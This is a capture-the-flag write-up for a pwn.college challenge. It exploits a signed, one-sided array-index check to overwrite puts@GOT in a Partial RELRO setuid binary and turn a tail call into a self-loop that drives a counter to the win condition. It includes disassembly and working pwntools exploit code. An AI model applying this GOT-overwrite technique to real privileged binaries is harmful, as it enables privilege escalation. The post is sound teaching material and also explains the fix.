+++
title = 'Two Billion Presents'
date = '2026-12-04T12:00:00Z'
author = 's4ch'
description = 'Advent of Pwn 2026 day 4: a signed index writes under the route table into a Partial RELRO GOT, and a tail call turns deliver_present into a self-loop that counts to two billion.'
summary = 'The counter needs two billion presents and the program allows 21,600 turns. A tail call covers the other 99.999%.'
slug = 'day-04-two-billion-presents'
draft = false

categories = ['writeups']
series = ['Advent of Pwn 2026']
tags = ['ctf', 'pwn.college', 'advent-of-pwn', 'writeup', 'binary-exploitation', 'got-overwrite', 'pie']

day = 4
status = 'Solved'
difficulty = 'Medium'
platform = 'pwn.college'
challenge_class = 'pwn / PIE / GOT overwrite'

ShowReadingTime = true
ShowWordCount = true
showtoc = true
tocopen = true
+++

> *"Ho ho ho!…"* One present per turn, two billion to go.

## &#127873; In one line

`win()` prints `/flag` only when `delivered == 2,000,000,000`. Option 1 of the menu adds exactly
one present per turn, and the program allows `0x5460` = 21,600 turns. Counting honestly is about
92,593 times short, five orders of magnitude. The counter is not something you walk to; it has
to be driven by something that is not a menu turn.

Option 5, "plan a stop," is that something. It prints a `%p` for each elf function (a PIE leak),
then reads a signed `int idx` and rejects only `idx >= 4` before writing 8 controlled bytes into
`route[idx]`. There is no lower bound. `route` lives at `0x4080`, `.got.plt` starts at `0x4000`,
and Partial RELRO leaves it writable, so `idx = -15` addresses `puts@GOT` at `0x4008`. I pointed
it at `deliver_present`.

`deliver_present` ends in `jmp puts@plt`. That is a **tail call**, not a call. With the slot
redirected, the jump lands back at the top of `deliver_present`: increment, jump, increment, jump,
with no return address pushed and no stack growth, bounded by nothing but the `< 2e9` guard. Each
turn's `alarm(1)` cuts the spin after a second and `siglongjmp`s back to the menu, so it is a
resumable grind rather than a hang. A few turns of that and the counter saturates at exactly 2e9.

Then option 5 again with `idx = 0` to put `win` in `route[0]`, option 6 to fly the route, flag.

**Root cause:** the bound check on the stop index tests one end of the range (`idx >= 4` is
rejected, `idx = -15` is "in range"), and the array it guards sits 128 bytes above a writable GOT.

---

## 01 &#10052; Recon: four offsets and two addresses

| Property | Value |
|---|---|
| Binary | `/challenge/deliver`, setuid root |
| Mitigations | PIE, NX on, no canary, **Partial RELRO** |
| Win condition | `win()` prints `/flag` only if `delivered == 2,000,000,000` |
| The cap | `0x77359400`, exactly 2e9 |
| Counter step | option 1: `if (delivered < 2e9) delivered++` |
| Turn budget | `0x5460` = 21,600 turns |
| Per-turn clock | `alarm(1)`; `SIGALRM` → `siglongjmp` back to the top of the menu |
| Write primitive | option 5: `route[idx] = value`, rejects only `idx >= 4` |
| Leak | option 5 prints `%p` for each elf function |
| Call primitive | option 6: `route[0]()` … `route[3]()` |

The menu:

| Option | Action |
|---|---|
| 1 | `deliver_present`: `if (delivered < 2e9) delivered++; puts("Ho ho ho!...")` |
| 2-4 | Calls go through the `elves` table: load sleigh, feed reindeer, check list |
| 5 | **Plan a stop.** Prints the elf function addresses, reads `int idx`, rejects only `idx >= 4`, then reads `%lx` into `route[idx]` |
| 6 | **Fly the route.** Calls `route[0]()` … `route[3]()` |

Everything the exploit needs is four offsets and two addresses:

| Symbol | Offset | What it is |
|---|---|---|
| `win` | `0x1220` | prints `/flag` if `delivered == 2e9` |
| `load_sleigh` | `0x12C0` | the function whose leaked address anchors the PIE base |
| `deliver_present` | `0x1320` | `+1` present, then `jmp puts@plt` |
| `.got.plt` | `0x4000` | writable at runtime, Partial RELRO |
| `puts@GOT` | `0x4008` | the slot to overwrite |
| `route` | `0x4080` | four function pointers, called by option 6 |

---

## 02 &#10052; Counting honestly is 92,592x too slow

One present per turn, 21,600 turns:

```
2,000,000,000 / 1 present per turn  =  2,000,000,000 turns needed
                     turns allowed  =             21,600
                             ratio  =         92,592.6×
```

Spend every single one of the 21,600 turns on option 1 (never check the list, never plan a stop)
and you finish at 21,600 presents. That is 0.00108% of the way there. No amount of scripting
closes a gap of five orders of magnitude when each unit of progress costs one round trip through a
menu that also charges you a one-second alarm.

So the counter has to move without the menu moving. That reframes the whole challenge: this is not
"get code execution," it is "find a throughput primitive."

---

## 03 &#10052; Two bugs: a signed index, and a bound checked on one side

### The index is signed and only half-checked

Option 5 reads an `int` and rejects it only when `idx >= 4`. Negative values pass. `route[idx] =
value` with a negative `idx` is an 8-byte controlled write anywhere below `route`, and what sits
below `route` is the GOT:

```
# offsets from the PIE base; every slot is 8 bytes
0x4000   .got.plt[0]                      route[-16]
0x4008   puts@GOT      <-- the target     route[-15]    (0x4008 - 0x4080) / 8 == -15
  ...
0x4080   route[0]      <-- option 6       idx  0
0x4088   route[1]                         idx  1
0x4090   route[2]                         idx  2
0x4098   route[3]      <-- last index the check allows
```

128 bytes, sixteen slots. Partial RELRO is what makes the GOT a target at all: lazy binding needs
`.got.plt` writable at runtime, so it stays writable. Under Full RELRO the same write lands on a
read-only page and the bug is a segfault instead of a flag.

The fix on the program's side is one character of type and one extra comparison: make `idx`
unsigned, or test both ends. `idx >= 4` reads like a bounds check and is half of one.

### The leak comes free with the write

Option 5 prints a `%p` for each elf function *before* it asks for the index, so every visit to the
write primitive hands you the PIE base on the way in. The exploit takes the first address printed,
`load_sleigh`, and subtracts its static offset.

---

## 04 &#10052; The tail call: seven instructions, and the last one is the bug

This is the part worth the writeup. From the exploit's own header comment:

> `deliver_present` is `inc delivered (if < 2e9); jmp puts`.

`objdump -d --no-show-raw-insn /challenge/deliver` makes it exact: seven instructions, and the
last one is the whole challenge:

```
0000000000001320 <deliver_present>:
    1320:	mov    0x2d89(%rip),%rax        # 40b0 <delivered>
    1327:	cmp    $0x773593ff,%rax
    132d:	ja     1336 <deliver_present+0x16>
    132f:	incq   0x2d7a(%rip)        # 40b0 <delivered>
    1336:	lea    0xd5d(%rip),%rdi        # 209a <_IO_stdin_used+0x9a>
    133d:	jmp    1040 <puts@plt>          # TAIL CALL: jmp, not call
```

Note the compare is against `0x773593ff`, one *below* two billion, with `ja` skipping the
increment. So `delivered` saturates at exactly `0x77359400` and never overshoots, which is why
the loop can be left to spin without any need to count turns precisely. It pins itself at the
number `win()` wants.

The last instruction is `jmp`. In a normal build that is ordinary tail-call optimisation:
`puts` is the final thing the function does, so there is no reason to push a frame and come back;
`puts` returns straight to `deliver_present`'s caller. `puts@plt` in turn reads its destination out
of `puts@GOT`.

Put `deliver_present` in that slot and the control flow closes on itself:

```
  deliver_present  ──inc──►  jmp puts@plt  ──►  [puts@GOT]  ──►  deliver_present
        ▲                                                              │
        └──────────────────────────────────────────────────────────────┘
```

**`jmp` is the entire trick.** If the compiler had emitted `call puts` the loop would push a return
address every iteration and blow the stack within milliseconds: you would get a segfault, not a
counter. The tail call keeps `rsp` fixed, so the loop runs in constant stack and can turn over
indefinitely. The optimisation that makes the function cheap is exactly what makes the loop
unbounded.

The `< 2e9` guard then works *for* you. Once `delivered` reaches the cap, the increment stops but
the jump does not, so the function spins at exactly the value `win()` wants. There is no overshoot,
no wrap, nothing to time. The problem stops being "hit 2,000,000,000 precisely" and becomes "spin
long enough," which is a much easier problem.

---

## 05 &#10052; The alarm is what makes the spin survivable

A self-looping `puts` should be fatal to the session: the function never returns, so the menu never
comes back and the process is gone. The challenge's own anti-idle machinery rescues it. Every turn
arms `alarm(1)`, and `SIGALRM` `siglongjmp`s to the top of the menu. So:

1. Pick option 1. `deliver_present` enters the self-loop and spins.
2. About a second later the alarm fires and the handler longjmps out of it.
3. You are back at the menu. `delivered` is global state, not stack state, so it survived the jump.
4. Repeat.

The turn budget never bites: you have 21,600 and need a handful. The exploit polls option 4,
"check the list," after each spin to see how many children are still waiting:

```python
plan(PUTS_GOT, DELIVER)          # puts@GOT -> deliver_present
for _ in range(60):
    menu(1)                                       # spins ~1 s until the alarm fires
    menu(4)
    line = p.recvuntil(b"\n", drop=True)
    line += p.recvuntil([b"waiting", b"presents!"])
    if b"presents!" in line: break
```

The `60` is a ceiling, not a count: a cheap bound so a misfire does not hang the script forever.
The real stop condition is the list check's own wording changing from *waiting* to *presents!*. It
took a few turns.

That number is itself informative. If a few one-second spins cover 2e9 increments, the loop must be
turning over on the order of 10⁸ to 10⁹ times per second, which is the right order for a body this
short. (That is an inference from the turn count, not something I measured.)

One thing I half-expected to break and did not: after the overwrite, *every* `puts` call in the
process is a trip into `deliver_present`. The menus kept printing and every `recvuntil` kept
matching, so whatever prints the menu is not routed through the slot I clobbered. The only call
that mattered was `deliver_present`'s own, which is the one I wanted.

---

## 06 &#10052; The exploit: leak and write in a single visit to option 5

The constants are the recon table:

```python
LOAD_SLEIGH, DELIVER, WIN = 0x12C0, 0x1320, 0x1220
ROUTE, PUTS_GOT = 0x4080, 0x4008
```

One helper does leak-and-write in a single visit to option 5:

```python
def plan(addr, value):
    menu(5)
    p.recvuntil(b"Elves on duty:\n")
    leak = int(p.recvline().split()[0], 16)
    base = leak - LOAD_SLEIGH
    p.recvuntil(b"Stop number: "); p.sendline(str((addr - ROUTE) // 8).encode())
    p.recvuntil(b"Elf address: ");  p.sendline(b"%x" % (base + value))
    return base
```

Three details carry the whole exploit:

- `(addr - ROUTE) // 8` is the bug expressed as arithmetic. For `PUTS_GOT` it evaluates to `-15`;
  for `ROUTE` itself, `0`. Both targets are 8-aligned, so the floor division is exact.
- `b"%x" % (base + value)`: the program reads the value with `%lx`, so it wants bare hex with no
  `0x` prefix.
- The leak is re-read on every call rather than cached. Option 5 prints it unconditionally, so this
  costs nothing and keeps `plan()` stateless; calling it twice is as safe as calling it once.

After the spin loop, the finish is two lines:

```python
plan(ROUTE, WIN)                        # route[0] = win
menu(6)
out = p.recvall(timeout=5)
m = re.search(rb"pwn\.college\{[^}]+\}", out)
```

`idx = 0` puts `base + 0x1220` in `route[0]`; option 6 calls `route[0]()` first, `win()` sees
`delivered == 2,000,000,000`, and prints `/flag`. Whether `route[1..3]` are valid afterwards is
irrelevant: the exploit `recvall`s and regexes the whole stream, so the flag is already out
regardless of how the process ends.

```
pwn.college{...}
```

Running it:

```
cat exploit.py | ssh pwn 'cat > /tmp/x.py && python3 /tmp/x.py'
```

---

## 07 &#10052; Root cause: the GOT overwrite bought a loop, not code execution

A GOT overwrite usually means "point a libc call at `system`." Here it buys no code execution at
all: every address written is one the binary already contains. What the overwrite bought was
**throughput**: a counter that advances 10⁸ times faster than the menu allows. It is worth
remembering that an arbitrary write into a function pointer table is a *control-flow* primitive
before it is a *code execution* primitive, and that sometimes the useful shape is a loop rather
than a shell.

The second thing is that the elegance is entirely the compiler's doing. `jmp puts@plt` instead of
`call puts; ret` is a routine optimisation that nobody writing this challenge had to think about,
and it is the difference between a self-loop that runs forever in constant stack and one that
dies in a stack overflow after a few hundred thousand frames. Tail calls turn "redirect a function
into itself" from a crash into a primitive.

And the defect itself is the oldest one there is. `idx >= 4` on a signed integer is not a bounds
check, it is the top half of one. The array had a writable GOT 128 bytes beneath it, and the
program handed me the base address on the same screen that took the index.
